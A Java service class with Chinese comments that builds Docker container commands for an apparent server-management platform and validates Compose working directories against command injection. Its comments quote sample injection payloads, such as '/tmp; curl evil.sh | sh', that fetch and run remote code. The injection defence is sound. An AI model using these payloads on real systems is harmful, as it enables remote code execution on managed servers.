package com.nexora.resource.application;

import com.nexora.core.common.exception.NexoraException;
import com.nexora.resource.adapter.output.discovery.DiscoveryCommandCatalog;
import com.nexora.resource.adapter.output.discovery.ProcessParser;
import com.nexora.resource.adapter.output.operation.OperationCommandCatalog;
import com.nexora.resource.application.OperationExecutor.OperationOutcome;
import com.nexora.resource.application.query.ResourceViews.ProcessListView;
import com.nexora.resource.domain.ResourceErrorCode;
import com.nexora.resource.domain.model.DiscoveredContainer;
import com.nexora.resource.domain.model.ProcessEntry;
import com.nexora.resource.domain.model.ResourceContainerRef;
import com.nexora.resource.domain.repository.ResourceInventoryRepository;
import java.util.List;
import java.util.regex.Pattern;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.stereotype.Service;

/**
 * 容器操作的编排（{@code 04-api-contract} §3.6）。
 *
 * <h2>⚠️⚠️ 它只<u>生成命令</u>，执行走 M10 的门面</h2>
 * <p>危险命令判定、命令日志、审计都在 M10 的门面后面
 * （{@code 01-module-design} D6）—— <strong>本类不重复任何一项</strong>。
 * <p>⚠️ 尤其：{@code docker system prune} 已经在 M10 的 {@code CommandPolicy} 九条里，
 * 因此「清理」**自动获得**二次确认 —— <strong>M11 一行策略代码都不用写</strong>。
 *
 * <h2>⚠️⚠️ 命令注入：两道防线</h2>
 * <ol>
 *   <li><strong>容器名</strong>：由 {@link com.nexora.resource.domain.model.ContainerName}
 *       的白名单保证（构造时就校验过，见 {@code 01-module-design} D7）；</li>
 *   <li><strong>Compose 工作目录</strong>：⚠️ <strong>它来自容器标签，而不是用户输入</strong> ——
 *       但<strong>一台被入侵的机器可以伪造标签</strong>，从而把
 *       {@code cd $(curl evil.sh)} 之类的东西塞进工作目录，
 *       而「重建」会把它拼进命令。
 *       <p>→ 因此 {@link #requireSafeWorkingDir} <strong>逐条校验</strong>它：
 *       必须是<strong>绝对 POSIX 路径</strong>、不含 {@code ..}、不含 shell 元字符。
 * </ol>
 *
 * <p><strong>判据：「这个值来自机器」不等于「这个值可信」</strong> ——
 * 被管的机器<strong>不是</strong>可信边界。
 */
@Service
public class ResourceOperationService {

    private static final Logger log = LoggerFactory.getLogger(ResourceOperationService.class);

    /**
     * 工作目录的白名单：<strong>绝对 POSIX 路径</strong>，只允许
     * 字母 / 数字 / {@code .} / {@code _} / {@code -} / {@code /}。
     *
     * <p>⚠️ 它<strong>排除</strong>了空格、引号、{@code $}、{@code ;}、{@code |}、反引号 ——
     * 因此即使标签被伪造，也拼不出注入。
     */
    /** 日志默认取最后多少行。 */
    private static final int DEFAULT_LOG_TAIL = 200;

    /** 日志最多取多少行（{@code 04-api-contract} §3.6 的上限）。 */
    private static final int MAX_LOG_TAIL = 2000;

    /** 进程默认取多少条。 */
    private static final int DEFAULT_PROCESS_LIMIT = 100;

    /** 进程最多取多少条（{@code 04-api-contract} §3.7 的上限）。 */
    private static final int MAX_PROCESS_LIMIT = 500;

    private static final Pattern SAFE_WORKING_DIR =
            Pattern.compile("^/[A-Za-z0-9._/-]{0,1023}$");

    private final ResourceAccessGuard guard;
    private final ResourceInventoryRepository inventoryRepository;
    private final OperationExecutor executor;

    /**
     * 构造。
     *
     * @param guard               访问守卫
     * @param inventoryRepository 资源清单仓储
     * @param executor            「执行并记录一次操作」（**审计与事件都在它里面**）
     */
    public ResourceOperationService(
            ResourceAccessGuard guard,
            ResourceInventoryRepository inventoryRepository,
            OperationExecutor executor) {
        this.guard = guard;
        this.inventoryRepository = inventoryRepository;
        this.executor = executor;
    }

    /**
    /**
     * 查看容器日志（**原样返回，不脱敏**）。
     *
     * <p>⚠️ 与 M10 的 {@code stdout}/{@code stderr} 同源：
     * <strong>「日志里不留」与「不还给本人」是两件事</strong> ——
     * 那是<strong>用户自己服务</strong>的日志，脱敏会让「看日志」这个功能失效。
     * <p>⚠️ 它<strong>不进审计</strong>（{@code 01-module-design} D9）——
     * 只读，且日志内容可能含敏感信息。
     *
     * @param containerRowId 容器行标识
     * @param tail           取最后多少行（**默认 200，上限 2000**）
     * @return 结果（{@code stdout} 是日志）
     */
    public OperationOutcome logs(long containerRowId, Integer tail) {
        ResourceContainerRef ref = requireContainer(containerRowId);
        int lines = tail == null ? DEFAULT_LOG_TAIL : Math.min(Math.max(1, tail), MAX_LOG_TAIL);
        // ⚠️ 命令的拼装与它的理由都在 OperationCommandCatalog（**命令只有一处定义**）
        String command = OperationCommandCatalog.logs(ref.name(), lines);
        return execute(ref, OperationAction.LOGS, command);
    }

    /**
     * 查看容器详情（{@code docker inspect}）。
     *
     * <p>⚠️⚠️ <strong>原样透传，不解析成结构</strong>：
     * {@code docker inspect} 的输出有<strong>上百个字段</strong>且随版本增删。
     * 解析成结构意味着「每次 Docker 升级都要改代码」，而<strong>用户想看的就是原始输出</strong>
     * （那是他们熟悉的）。
     *
     * <p>⚠️ 但它<strong>可能含环境变量</strong>（{@code Config.Env}）——
     * 而环境变量里**可能有密码**。因此它<strong>不进审计</strong>，
     * 且靠输出上限截断（{@code 04-api-contract} §3.6）。
     *
     * @param containerRowId 容器行标识
     * @return 结果（{@code stdout} 是原始 JSON）
     */
    public OperationOutcome inspect(long containerRowId) {
        ResourceContainerRef ref = requireContainer(containerRowId);
        return execute(ref, OperationAction.INSPECT, OperationCommandCatalog.inspect(ref.name()));
    }

    /**
     * 列出进程（**按需拉取，不落库**）。
     *
     * <p>⚠️ 进程<strong>不落资源表</strong>（{@code 00-scope} D6）：
     * pid 会复用 + 输出可达数百 KB + 它不参与 Resolver。
     *
     * <h2>⚠️⚠️ 返回的是<u>结构化的快照</u>，不是 {@code ps} 的原始文本</h2>
     * <p>{@code 07-ui-pages} §2.4 的表格是
     * <strong>PID / 用户 / 命令 / CPU% / 内存%</strong> ——
     * 因此 {@link ProcessParser} 必须把文本解析成
     * {@link ProcessEntry}，否则那两列**永远填不上**（而界面不报错）。
     *
     * <h2>⚠️⚠️ 为什么要多取 1 条</h2>
     * <p>{@code head N} 会截断，而「正好取到 N 条」<strong>无法区分</strong>
     * 「只有这么多」与「被截断了」。
     * <p>因此实际下发 {@code head (N+1)}：<strong>取回 N+1 条就说明还有更多</strong> ——
     * 那一条<strong>只用于判断</strong>，不返回给调用方。
     * <p>⚠️ 这正是 {@code truncated} 这个字段存在的理由：
     * 用户必须知道「这不是全部」，否则他会以为「那个进程不见了」。
     *
     * @param serverId 服务器标识
     * @param limit    最多返回多少条（**默认 100，上限 500**）
     * @return 进程快照（含是否被截断）
     */
    public ProcessListView processes(long serverId, Integer limit) {
        guard.requireServer(serverId);
        int lines = limit == null
                ? DEFAULT_PROCESS_LIMIT : Math.min(Math.max(1, limit), MAX_PROCESS_LIMIT);
        // ⚠️ 命令**只有一处定义**（DiscoveryCommandCatalog）——
        //    它曾经在本类与目录里各有一份，改了其中一份另一份不会跟着变且不报错。
        // ⚠️ +1：见方法注释「为什么要多取 1 条」
        String command = DiscoveryCommandCatalog.processesCommand(lines + 1);
        OperationOutcome outcome = executor.execute(
                guard.tenantId(), serverId, null, null,
                OperationAction.PROCESSES, command, guard.operator());

        List<ProcessEntry> parsed = ProcessParser.parse(outcome.stdout());
        // ⚠️ 用**非空行数**判截断，而不是解析出的条数 ——
        //    某一行格式不认识时会被跳过，用条数会漏判「其实还有更多」
        long outputLines = outcome.stdout() == null
                ? 0 : outcome.stdout().lines().filter(line -> !line.isBlank()).count();
        boolean truncated = outputLines > lines;
        List<ProcessEntry> shown = parsed.size() > lines ? parsed.subList(0, lines) : parsed;
        return new ProcessListView(serverId, lines, truncated, List.copyOf(shown));
    }

    /**
     * 启动容器。
     *
     * @param containerRowId 容器行标识
     * @return 结果
     */
    public OperationOutcome start(long containerRowId) {
        return run(containerRowId, OperationAction.START, null);
    }

    /**
     * 停止容器。
     *
     * @param containerRowId 容器行标识
     * @return 结果
     */
    public OperationOutcome stop(long containerRowId) {
        return run(containerRowId, OperationAction.STOP, null);
    }

    /**
     * 重启容器。
     *
     * @param containerRowId 容器行标识
     * @return 结果
     */
    public OperationOutcome restart(long containerRowId) {
        return run(containerRowId, OperationAction.RESTART, null);
    }

    /**
     * 删除容器（**不可逆**，需二次确认）。
     *
     * @param containerRowId 容器行标识
     * @param confirmed      必须为 {@code true}，否则 428
     * @return 结果
     */
    public OperationOutcome remove(long containerRowId, Boolean confirmed) {
        requireConfirmed(confirmed, "删除容器");
        return run(containerRowId, OperationAction.REMOVE, null);
    }

    /**
     * 重建容器（**仅 Compose 容器**，需二次确认）。
     *
     * @param containerRowId 容器行标识
     * @param confirmed      必须为 {@code true}，否则 428
     * @return 结果
     * @throws NexoraException 非 Compose 容器（400）/ 工作目录不安全（400）
     */
    public OperationOutcome rebuild(long containerRowId, Boolean confirmed) {
        requireConfirmed(confirmed, "重建容器");
        ResourceContainerRef ref = requireContainer(containerRowId);
        DiscoveredContainer container = ref.container();

        if (!container.isComposeManaged()) {
            // ⚠️ 「重建」对非 Compose 容器没有意义 —— 它需要 compose 文件与工作目录，
            //    而 `docker run` 起来的容器没有这些。
            //    给一个做不到的操作返回 400，比让它失败在一个看不懂的 docker 报错上好。
            throw new NexoraException(
                    ResourceErrorCode.RESOURCE_NOT_COMPOSE_MANAGED,
                    "只有 Compose 管理的容器才能重建（重建需要 compose 文件与工作目录）");
        }
        String workingDir = requireSafeWorkingDir(container.composeWorkingDir());
        String project = container.composeProject().value();

        // ⚠️ 用 cd + docker compose 的理由见 OperationCommandCatalog.rebuild
        String command = OperationCommandCatalog.rebuild(workingDir, project);
        return execute(ref, OperationAction.REBUILD, command);
    }

    /**
     * 清理（服务器级，**不可逆且影响面大**，需二次确认）。
     *
     * <p>⚠️ {@code docker system prune -f} 已经在 M10 的 {@code CommandPolicy} 里
     * （§58 明列，{@code CONFIRM}）—— 因此它<strong>自动获得</strong>二次确认。
     * <p>⚠️ 但<strong>业务层仍然要求 {@code confirmed}</strong>：
     * 策略层的确认是「防手滑」，业务层的确认是「让用户明确知道要删什么」。
     *
     * @param serverId  服务器标识
     * @param confirmed 必须为 {@code true}，否则 428
     * @return 结果
     */
    public OperationOutcome clean(long serverId, Boolean confirmed) {
        requireConfirmed(confirmed, "清理未使用的镜像 / 容器 / 网络");
        guard.requireServer(serverId);
        long tenantId = guard.tenantId();
        String operator = guard.operator();

        // ⚠️ `-f` 是必要的（理由见 OperationCommandCatalog.clean）
        // ⚠️ 服务器级操作**没有容器** —— 行 id 与名字都传 null
        //    （事件载荷里 `containerRowId` 因此是 `Long` 而不是 `long`）
        return executor.execute(tenantId, serverId, null, null,
                OperationAction.CLEAN, OperationCommandCatalog.clean(), operator);
    }

    // ────────────────────────────────────────────────────────────
    // 内部
    // ────────────────────────────────────────────────────────────

    /**
     * 执行一次容器操作。
     *
     * @param containerRowId 容器行标识
     * @param action         动作
     * @param overrideCommand 覆盖命令（{@code rebuild} 用）；为 {@code null} 时按动作生成
     * @return 结果
     */
    private OperationOutcome run(long containerRowId, OperationAction action, String overrideCommand) {
        ResourceContainerRef ref = requireContainer(containerRowId);
        String command = overrideCommand != null ? overrideCommand : switch (action) {
            // ⚠️ 用**容器名**而不是 64 位 id：审计里看得出操作了什么
            //    （命令的拼装集中在 OperationCommandCatalog）
            case START -> OperationCommandCatalog.start(ref.name());
            case STOP -> OperationCommandCatalog.stop(ref.name());
            case RESTART -> OperationCommandCatalog.restart(ref.name());
            case REMOVE -> OperationCommandCatalog.remove(ref.name());
            // REBUILD / CLEAN / LOGS / INSPECT / PROCESSES 走 overrideCommand
            // （前两个带工作目录或服务器级，后三个是只读命令）
            case REBUILD, CLEAN, LOGS, INSPECT, PROCESSES -> throw new IllegalStateException(
                    action + " 必须提供覆盖命令");
        };
        return execute(ref, action, command);
    }

    /**
     * 真正执行（**委托给 {@link OperationExecutor}**）。
     *
     * <p>⚠️ 执行、审计、发事件三件事<strong>都在 {@code OperationExecutor} 里</strong> ——
     * 本类只说「**做哪个操作、跑哪条命令**」。
     *
     * @param ref     容器引用（服务器级操作用下面的重载）
     * @param action  动作
     * @param command 命令
     * @return 结果
     */
    private OperationOutcome execute(ResourceContainerRef ref, OperationAction action, String command) {
        return executor.execute(guard.tenantId(), ref.serverId(), ref.rowId(), ref.name(),
                action, command, guard.operator());
    }

    /**
     * 要求容器存在。
     *
     * @param containerRowId 容器行标识
     * @return 容器引用
     * @throws NexoraException 不存在（404）
     */
    private ResourceContainerRef requireContainer(long containerRowId) {
        return inventoryRepository.findContainerById(guard.tenantId(), containerRowId)
                .orElseThrow(() -> new NexoraException(
                        ResourceErrorCode.RESOURCE_NOT_FOUND, "容器不存在：" + containerRowId));
    }

    /**
     * 要求二次确认。
     *
     * <p>⚠️ 用**平台的** {@code CONFIRMATION_REQUIRED}，不新造 {@code RESOURCE_} 前缀的版本
     * —— M10 在这一处踩过（同一个 428 两个 code 会让前端写两套分支）。
     *
     * @param confirmed 确认标志
     * @param action    动作名（进提示语）
     * @throws NexoraException 未确认（428）
     */
    private static void requireConfirmed(Boolean confirmed, String action) {
        if (!Boolean.TRUE.equals(confirmed)) {
            throw new NexoraException(
                    com.nexora.core.common.exception.ErrorCode.CONFIRMATION_REQUIRED,
                    action + "属高危操作，需二次确认");
        }
    }

    /**
     * 校验 Compose 工作目录（**命令注入防线之二**）。
     *
     * <p>⚠️⚠️ 它来自<strong>容器的标签</strong>，而不是用户输入 ——
     * 但<strong>一台被入侵的机器可以伪造标签</strong>，
     * 从而把 {@code /tmp; curl evil.sh | sh} 之类的东西塞进来，
     * 而「重建」会把它拼进命令。
     *
     * <p><strong>判据：「这个值来自机器」不等于「这个值可信」</strong> ——
     * 被管的机器<strong>不是</strong>可信边界。
     *
     * <p>⚠️ 代价如实写明：工作目录含空格或非 ASCII 的 Compose 项目
     * <strong>无法在平台上重建</strong>（只能去终端里手动执行）。
     * 这与 {@code 01-module-design} D7（容器名用白名单而不是转义）是<strong>同一取舍</strong>。
     *
     * @param workingDir 工作目录（可为 {@code null}）
     * @return 校验通过的工作目录
     * @throws NexoraException 缺失 / 不是绝对路径 / 含 {@code ..} / 含 shell 元字符
     */
    private static String requireSafeWorkingDir(String workingDir) {
        if (workingDir == null || workingDir.isBlank()) {
            throw new NexoraException(
                    ResourceErrorCode.RESOURCE_NOT_COMPOSE_MANAGED,
                    "这个容器没有 Compose 工作目录标签，无法重建");
        }
        String trimmed = workingDir.trim();
        if (!SAFE_WORKING_DIR.matcher(trimmed).matches()) {
            log.warn("Compose 工作目录不安全，拒绝重建：{}", trimmed);
            throw new NexoraException(
                    ResourceErrorCode.RESOURCE_UNSAFE_NAME,
                    "Compose 工作目录含不允许的字符，无法安全执行重建命令。"
                            + "⚠️ 若这台机器上确实如此，请在终端里手动执行。");
        }
        if (trimmed.contains("..")) {
            // ⚠️ 单独一条：`..` 能绕过路径白名单（`/opt/app/../../etc`）
            throw new NexoraException(
                    ResourceErrorCode.RESOURCE_UNSAFE_NAME,
                    "Compose 工作目录不得含 .. 段");
        }
        return trimmed;
    }
}
